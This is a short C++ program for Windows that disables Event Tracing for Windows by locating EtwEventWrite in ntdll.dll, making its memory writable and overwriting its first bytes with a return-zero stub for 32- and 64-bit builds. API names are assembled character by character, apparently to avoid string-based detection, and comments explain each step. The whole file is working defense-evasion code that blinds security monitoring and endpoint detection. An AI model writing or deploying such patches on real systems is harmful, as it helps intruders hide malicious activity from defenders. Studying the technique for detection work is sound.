#include <iostream>  
#include <Windows.h>  
  
using namespace std;  
  
typedef BOOL(WINAPI* VirtualProtect_t)(LPVOID, SIZE_T, DWORD, PDWORD); //pointer for winapi 
wchar_t sKernel32W[] = { L'k', L'e', L'r', L'n', L'e', L'l', L'3', L'2', L'.', L'd', L'l', L'l', 0x0 };  // create buffer sKernel32W, fill with L"kernel32.dll"
  
int DisableETW() {  
    unsigned char sVirtualProtect[] = { 'V','i','r','t','u','a','l','P','r','o','t','e','c','t', 0x0 };  // create buffer sVirtualProtect, fill with 'VirutalProtect'
    VirtualProtect_t VirtualProtectFunction = (VirtualProtect_t)GetProcAddress(GetModuleHandle(sKernel32W), (LPCSTR)sVirtualProtect);  // create pointer to VirtualProtect function from kernel32.dll
    DWORD oldprotect = 0;  
    unsigned char sEtwEventWrite[] = { 'E', 't', 'w', 'E', 'v', 'e', 'n', 't', 'W', 'r', 'i', 't', 'e', 0x0 }; // create buffer sEtwEventWrite, fill with 'EtwEventWrite' 
    void* pEventWrite = GetProcAddress(GetModuleHandle(L"ntdll.dll"), (LPCSTR)sEtwEventWrite); // create pointer to EtwEventWrite function from ntdll.dll
    VirtualProtectFunction(pEventWrite, 4096, PAGE_EXECUTE_READWRITE, &oldprotect);  // make it so you can write to the EtwEventWrite function
  
#ifdef _WIN64  // if 64bit
    memcpy(pEventWrite, "\x48\x33\xc0\xc3", 4); // xor rax rax, ret -- clear return register and return
#else // if not 64bit
    memcpy(pEventWrite, "\x33\xc0\xc2\x14\x00", 5); // xor eax eax, ret 14 -- same thing except for 32bit, ret 14
#endif  
    VirtualProtectFunction(pEventWrite, 4096, oldprotect, &oldprotect); // fix the protection settings that you disabled before 
    FlushInstructionCache(GetCurrentProcess(), pEventWrite, 4096);  // flush instruction cache so that your new EtwEventWrite function is used instead
    return 0;  
}  
  
  
int main() {   
    cout << "type any character";  
    getchar();  
    DisableETW();  
    cout << "type any character";  
    getchar();  
} // fyi this doesn't actually change the file for real it just modifies it in memory so that things that come after won't show up in etw.... might need to figure out some other way to do things bc other stuff relies on etw 
